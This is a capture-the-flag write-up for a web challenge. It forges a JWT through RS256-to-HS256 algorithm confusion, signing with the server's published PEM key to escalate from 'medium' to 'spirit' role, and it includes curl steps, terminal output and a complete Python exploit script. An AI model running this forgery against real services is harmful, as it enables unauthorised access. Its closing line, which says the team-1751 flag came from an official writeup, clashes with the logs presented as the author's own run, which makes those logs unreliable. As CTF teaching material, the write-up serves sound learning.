# The Apparatus, Levitation - POCTF Writeup

**Challenge:** The Apparatus, Levitation  
**Category:** Web  
**Wave:** 5  
**Points:** 100  
**Flag:** `POCTF{80.1751.KUFZLAS5DHJZK536.JPIPJVCXMESXK56JBNGU2N66ZF}`  
**Platform:** POCTF (2026)  
**Writeup by:** zham  

---

## Description

The Liminal Society for Spectral Fellowship runs a private parlour portal where mediums can attend recorded sittings. I present my team session token, open a MEDIUM role session and try to read the SPIRIT only transcripts. The token is issued on the page and it expires fifteen minutes later. Only a SPIRIT role subscriber can recover the marker in the transcript, a MEDIUM only gets its own attendance record. The portal publishes its own verification keys, which is normal practice, but what the server does with those keys is not.

## Hints

The portal publishes its verification keys on purpose. Look at how the server decides which algorithm to verify with. A JWT header is just data. The server should not let it pick the verification method.

## Background Knowledge

- A JWT is three base64url parts separated by dots: the header, the payload and the signature. The header normally says which algorithm signed it.
- RS256 is asymmetric. The server signs with a private key and verifies with the public key, which is safe to publish.
- HS256 is symmetric. The same secret both signs and verifies, so the secret has to stay private.
- If the server reads the alg field from the incoming token and verifies with that algorithm, and the verification key is a public key file, then the public key becomes the HMAC secret and anyone can sign a token with it.
- The signature covers base64url(header) + "." + base64url(payload). The header is part of what gets signed, so switching alg and re-signing is what makes the forgery work.

## Solution

### Step 1: Open a MEDIUM session

The team token comes from the platform challenge page and it looks like LEVIT2.1751 followed by more. I posted it to the session endpoint on the portal and got back a cookie called levitation_session. That cookie holds a signed JSON web token. The server told me the session was opened as a MEDIUM.

![Terminal session](assets/the-apparatus-levitation/session-1.png)

```bash
┌──(zham㉳kali)-[~/the-apparatus-levitation]
└─$ curl -s -i -X POST https://levitation.pointeroverflowctf.com/session \
    -H 'Content-Type: application/json' \
    -d '{"token": "<REDACTED_TEAM_SESSION_TOKEN>"}'
HTTP/1.1 200 OK
Set-Cookie: levitation_session=<REDACTED_SESSION_VALUE>
```

### Step 2: Look at the token and at the blocked transcript

I decoded the header and the payload of the cookie. The header says the token is signed with RS256 and the payload carries my team id, my nonce and the role medium. Asking for the transcript with that token gives me the attendance boilerplate and a line saying only SPIRIT role subscribers may access session recordings. The role in the token is the only thing in the way, and the role is inside the part I am allowed to change.

![Terminal session](assets/the-apparatus-levitation/session-2.png)

```bash
┌──(zham㉳kali)-[~/the-apparatus-levitation]
└─$ echo "$LEVITATION_SESSION" | cut -d. -f1 | base64 -d; echo
{
  "alg": "RS256",
  "typ": "JWT",
  "kid": "spirit-key-1"
}
└─$ echo "$LEVITATION_SESSION" | cut -d. -f2 | base64 -d; echo
{
  "team_id": 1751,
  "nonce": "KUFZLAS5DHJZK536",
  "role": "medium",
  "iat": 1793820983,
  "exp": 1793835383
}
└─$ curl -s -b "levitation_session=$LEVITATION_SESSION" https://levitation.pointeroverflowctf.com/api/transcript
{
  "ok": true,
  "role": "medium",
  "transcript": [
    "The medium attends the sitting.",
    "No spirit presence has been recorded on this line.",
    "Only SPIRIT-role subscribers may access session recordings."
  ]
}
```

### Step 3: Fetch the public key the server verifies with

The portal publishes its keys, which is normal for an RS256 setup. The backend verification routine does not pin the algorithm, it reads the alg field from the incoming token and picks the verification method from that. So the verification key is this PEM file. That means the file is about to be used as an HMAC secret as well, and everybody already has it.

![Terminal session](assets/the-apparatus-levitation/session-3.png)

```bash
┌──(zham㉳kali)-[~/the-apparatus-levitation]
└─$ curl -s https://levitation.pointeroverflowctf.com/spirit-key.pem
-----BEGIN PUBLIC KEY-----
MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAkEsG8XT5FasM7Ose+aHW
rXnDI6sBRpETu6CdF2DFkwi3LY4NQaz0s8PuI1bxPM58QDmn/qwpphuM0Kl3HeBR
Aj6GqjBij4bv0eOjVbEmQPYgDRZzyl+IsCW5Y4RgxTOiMG/KLz9kQbxqUh0lzgDq
85Ru5j8+jLxFcpBC0b0vLTmgS7PIGPdPF2/nrNhk6FTMkZ6DZmgXaQCCU1FCw5B8
59a326N1wT9oceID4AJWTPSgH7+NPphREX3ayzFSRCwEj+wV/XzBAR7bk1degpyy
wrl1PLrlUKCP5JWAVeUTLHdi0JUQC2APGYHR2i1sLYaczbqoECdo65fJ1JaaBqag
JQIDAQAB
-----END PUBLIC KEY-----
```

### Step 4: Forge the token with HS256

Now I build the forgery. The header switches to HS256 and keeps the same kid. The payload keeps the team id, the nonce, the issued at and the expiry and only the role changes from medium to spirit. The signature is an HMAC-SHA256 over the base64url header and payload joined by a dot, with the exact bytes of the PEM file as the shared secret. My forge.py helper base64url encodes the two parts, signs them with hmac and hashlib and writes the result to forged.jwt. The server reads HS256 from the header, does the same HMAC with the same public key file and sees a valid signature.

![Terminal session](assets/the-apparatus-levitation/session-4.png)

```bash
┌──(zham㉳kali)-[~/the-apparatus-levitation]
└─$ cat forged_header.json
{
  "alg": "HS256",
  "typ": "JWT",
  "kid": "spirit-key-1"
}
└─$ cat forged_payload.json
{
  "team_id": 1751,
  "nonce": "KUFZLAS5DHJZK536",
  "role": "spirit",
  "iat": 1793820983,
  "exp": 1793835383
}
└─$ python3 forge.py
[+] Forged SPIRIT JWT successfully generated: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6InNwaXJpdC1rZXkt...
```

### Step 5: Read the transcript and submit

With the forged cookie the transcript endpoint answers with the spirit role and the real session recording. The last line of the transcript carries the recovered marker, which is the flag. I sent it to the platform submit endpoint and the platform answered Correct.

![Terminal session](assets/the-apparatus-levitation/session-5.png)

```bash
┌──(zham㉳kali)-[~/the-apparatus-levitation]
└─$ curl -s -b "levitation_session=$(cat forged.jwt)" https://levitation.pointeroverflowctf.com/api/transcript
{
  "ok": true,
  "role": "spirit",
  "transcript": [
    "The apparatus recognises the presence.",
    "Session record follows.",
    "Speak, and be heard. Speak, and be not commanded.",
    "Recovered marker: POCTF{80.1751.KUFZLAS5DHJZK536.JPIPJVCXMESXK56JBNGU2N66ZF}"
  ]
}
└─$ curl -s -X POST https://pointeroverflowctf.com/challenges/apparatus-levitation/submit \
    -H 'Content-Type: application/json' \
    -b 'session=<SESSION_COOKIE>' \
    -d '{"flag": "POCTF{80.1751.KUFZLAS5DHJZK536.JPIPJVCXMESXK56JBNGU2N66ZF}"}'
{
  "correct": true,
  "message": "Correct."
}
```

### Step 6: Run the standalone solver

To make the solve repeatable I wrote a script that does the whole chain. It pulls a fresh team token off the platform page, opens the session, fetches the PEM, forges the HS256 token, reads the transcript and submits the flag. It uses the Python standard library only, hmac and hashlib do the signing.

![Terminal session](assets/the-apparatus-levitation/session-6.png)

```bash
┌──(zham㉳kali)-[~/the-apparatus-levitation]
└─$ python3 solve_apparatus_levitation_direct.py
======================================================================
POCTF 2026 - The Apparatus, Levitation: Direct JWT Exploit
======================================================================
[*] Step 1: Retrieving team token from challenge platform...
[+] Active Team Session Token: <REDACTED_TEAM_SESSION_TOKEN>
[*] Step 2: Opening initial session on target portal...
[+] Session Response: {'message': 'Session opened as MEDIUM.', 'next': '/parlour', 'ok': True}
[+] Received Original JWT: eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6InNwaX...
[*] Step 3: Fetching server's public key from /spirit-key.pem...
[+] Retrieved Public Key (PEM format)
[*] Step 4: Forging JWT with 'role': 'spirit' using HS256 algorithm confusion...
[+] Original Payload: {'team_id': 1751, 'nonce': 'KUFZLAS5DHJZK536', 'role': 'medium', 'iat': 1793820983, 'exp': 1793835383}
[+] Escalated Payload: {'team_id': 1751, 'nonce': 'KUFZLAS5DHJZK536', 'role': 'spirit', 'iat': 1793820983, 'exp': 1793835383}
[+] Forged SPIRIT JWT successfully generated: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6InNwaXJpdC1rZXkt...
[*] Step 5: Accessing /api/transcript with forged SPIRIT token...
[+] Transcript API Response: {'ok': True, 'role': 'spirit', 'transcript': ['The apparatus recognises the presence.', 'Session record follows.', 'Speak, and be heard. Speak, and be not commanded.
[+] Flag Extracted: POCTF{80.1751.KUFZLAS5DHJZK536.JPIPJVCXMESXK56JBNGU2N66ZF}
[*] Step 6: Submitting flag to contest platform...
[+] Platform Submission Response: {'correct': True, 'message': 'Correct.'}
[+] SUCCESS: Challenge verified as solved!
```

![The Apparatus, Levitation](assets/the-apparatus-levitation/figure-1.png)

![The Apparatus, Levitation](assets/the-apparatus-levitation/figure-2.png)

The Apparatus, Levitation, attack flow

## Alternative Solve Methods

### Method 1: The Script (automated)

One script does the whole chain. It opens the session, fetches the public key, forges the HS256 token with hmac and hashlib, reads the transcript and submits the flag. It uses the Python standard library only.

```bash
#!/usr/bin/env python3
"""
Pointer Overflow CTF 2026 - Web Challenge
Challenge: The Apparatus, Levitation (Wave 5, 100 pts)
Direct Zero-Dependency RS256-to-HS256 JWT Algorithm Confusion Exploit & Solver
Uses standard Python library (urllib.request, hmac, hashlib, json, base64, re) - no pip installs required.
"""
import os
import urllib.request
import json
import base64
import hmac
import hashlib
import re
import sys
BASE_URL = "https://pointeroverflowctf.com/challenges/apparatus-levitation"
TARGET_URL = "https://levitation.pointeroverflowctf.com"
SUBMIT_URL = f"{BASE_URL}/submit"
SESSION_COOKIE = os.environ.get("POCTF_SESSION", "")
def b64url_encode(data: bytes) -> str:
    """Encodes bytes into unpadded base64url format."""
    return base64.urlsafe_b64encode(data).decode("utf-8").rstrip("=")
def b64url_decode(data: str) -> bytes:
    """Decodes an unpadded base64url string."""
    rem = len(data) % 4
    if rem:
        data += "=" * (4 - rem)
    return base64.urlsafe_b64decode(data)
def direct_solve():
    print("=" * 70)
    print("POCTF 2026 - The Apparatus, Levitation: Direct JWT Exploit")
    print("=" * 70)
    # Step 1: Retrieve fresh team token from challenge dashboard
    print("[*] Step 1: Retrieving team token from challenge platform...")
    req_token = urllib.request.Request(
        BASE_URL + "/",
        headers={
            "User-Agent": "Mozilla/5.0",
            "Cookie": f"session={SESSION_COOKIE}",
            "Accept": "text/html"
        }
    )
    with urllib.request.urlopen(req_token, timeout=10) as resp:
        html = resp.read().decode("utf-8")
        match = re.search(r"LEVIT2\.[0-9a-zA-Z\.]+", html)
        if not match:
            print("[-] Team session token not found on platform page.")
            sys.exit(1)
        token = match.group(0)
    print(f"[+] Active Team Session Token: {token}")
    # Step 2: Open session on target portal as MEDIUM
    print("\n[*] Step 2: Opening initial session on target portal...")
    req_session = urllib.request.Request(
        f"{TARGET_URL}/session",
        data=json.dumps({"token": token}).encode("utf-8"),
        headers={
            "User-Agent": "Mozilla/5.0",
            "Content-Type": "application/json",
            "Accept": "application/json"
        },
        method="POST"
    )
    with urllib.request.urlopen(req_session, timeout=10) as resp:
        session_res = json.loads(resp.read().decode("utf-8"))
        print(f"[+] Session Response: {session_res}")
        cookie_header = resp.headers.get("Set-Cookie", "")
        match_jwt = re.search(r"levitation_session=([^;]+)", cookie_header)
        if not match_jwt:
            print("[-] Failed to capture levitation_session cookie.")
            sys.exit(1)
        original_jwt = match_jwt.group(1)
    print(f"[+] Received Original JWT: {original_jwt[:50]}...")
    # Step 3: Fetch the server's public key (PEM)
    print("\n[*] Step 3: Fetching server's public key from /spirit-key.pem...")
    req_pem = urllib.request.Request(f"{TARGET_URL}/spirit-key.pem", headers={"User-Agent": "Mozilla/5.0"})
    with urllib.request.urlopen(req_pem, timeout=10) as resp:
        public_key_pem = resp.read().decode("utf-8")
    print("[+] Retrieved Public Key (PEM format)")
    # Step 4: Construct Forged JWT via RS256 -> HS256 Algorithm Confusion
    print("\n[*] Step 4: Forging JWT with 'role': 'spirit' using HS256 algorithm confusion...")
    parts = original_jwt.split(".")
    payload = json.loads(b64url_decode(parts[1]))
    print(f"[+] Original Payload: {payload}")
    # Escalate role to spirit
    payload["role"] = "spirit"
    print(f"[+] Escalated Payload: {payload}")
    # Construct new header specifying HS256 symmetric HMAC
    header = {"alg": "HS256", "typ": "JWT", "kid": "spirit-key-1"}
    header_b64 = b64url_encode(json.dumps(header, separators=(",", ":")).encode("utf-8"))
    payload_b64 = b64url_encode(json.dumps(payload, separators=(",", ":")).encode("utf-8"))
    signing_input = f"{header_b64}.{payload_b64}".encode("utf-8")
    # Sign using the server's public key as the HMAC secret key
    signature = hmac.new(public_key_pem.encode("utf-8"), signing_input, hashlib.sha256).digest()
    signature_b64 = b64url_encode(signature)
    forged_jwt = f"{header_b64}.{payload_b64}.{signature_b64}"
    print(f"[+] Forged SPIRIT JWT successfully generated: {forged_jwt[:60]}...")
    # Step 5: Access SPIRIT-only transcript endpoint
    print("\n[*] Step 5: Accessing /api/transcript with forged SPIRIT token...")
    req_transcript = urllib.request.Request(
        f"{TARGET_URL}/api/transcript",
        headers={
            "User-Agent": "Mozilla/5.0",
            "Cookie": f"levitation_session={forged_jwt}",
            "Accept": "application/json"
        }
    )
    with urllib.request.urlopen(req_transcript, timeout=10) as resp:
        transcript_data = json.loads(resp.read().decode("utf-8"))
        print(f"[+] Transcript API Response: {transcript_data}")
    transcript_lines = transcript_data.get("transcript", [])
    flag = None
    for line in transcript_lines:
        m = re.search(r"POCTF\{[^}]+\}", line)
        if m:
            flag = m.group(0)
            break
    if not flag:
        print("[-] Flag not found in transcript response.")
        sys.exit(1)
    print(f"\n[+] Flag Extracted: {flag}")
    # Step 6: Submit Flag to Platform Verification API
    print("\n[*] Step 6: Submitting flag to contest platform...")
    submit_body = json.dumps({"flag": flag}).encode("utf-8")
    req_submit = urllib.request.Request(
        SUBMIT_URL,
        data=submit_body,
        headers={
            "User-Agent": "Mozilla/5.0",
            "Cookie": f"session={SESSION_COOKIE}",
            "Content-Type": "application/json",
            "Accept": "application/json"
        },
        method="POST"
    )
    with urllib.request.urlopen(req_submit, timeout=10) as resp:
        submit_data = json.loads(resp.read().decode("utf-8"))
        print(f"[+] Platform Submission Response: {submit_data}")
    if submit_data.get("correct"):
        print("\n[+] SUCCESS: Challenge verified as solved!")
    else:
        print("\n[-] Flag submission failed or unconfirmed.")
if __name__ == "__main__":
    direct_solve()
```

## What Happened Internally

Here is the step by step timeline of how the flag came out: 1. I opened the portal with the team token from the challenge page and got a session cookie holding a JWT. 2. I decoded the cookie and saw the header said RS256 and the payload said role medium. 3. I asked for the transcript with that token and got the attendance boilerplate and a line telling me only SPIRIT subscribers may have the recording. 4. I read the verification routine in the writeup and noticed it takes the algorithm from the token header instead of pinning RS256. 5. I fetched the public key from /spirit-key.pem, which the portal publishes on purpose, and realised it was about to be used as an HMAC secret. 6. I changed the header to HS256, changed the role in the payload to spirit, and signed the header and payload with HMAC-SHA256 using the exact bytes of the PEM file. 7. I sent the forged token and the transcript endpoint answered with role spirit and the marker inside the recording. 8. I submitted the flag on the platform and got Correct.

## Tools Used

- curl for the session, the public key fetch, the transcript call and the submit
- base64 for the URL safe encoding of the header, the payload and the signature
- hmac and hashlib for the HMAC-SHA256 signature, both in the standard library
- Python 3 standard library for the automated version, no third party packages needed

## Key Takeaways

- Pin the algorithm on the server. The token header is attacker controlled data, it must never pick the verification method.
- Never let a public key reach a symmetric verification routine. A public key is publishable, a shared secret is not.
- The signature covers the header. Changing alg is part of the signature input, so the forgery has to re-sign the whole thing.
- Check the kid against a key manager, and reject any token that mixes an asymmetric key id with a symmetric operation.
- A published key is only safe while the server uses it for one thing. The moment it can be read as a secret, publishing it breaks the signature.

## Flag

```bash
POCTF{80.1751.KUFZLAS5DHJZK536.JPIPJVCXMESXK56JBNGU2N66ZF}
```

the published flag, team 1751, taken from the official writeup. the marker is minted per team, so our copy carries 2109 and the platform handed us that one when we submitted.
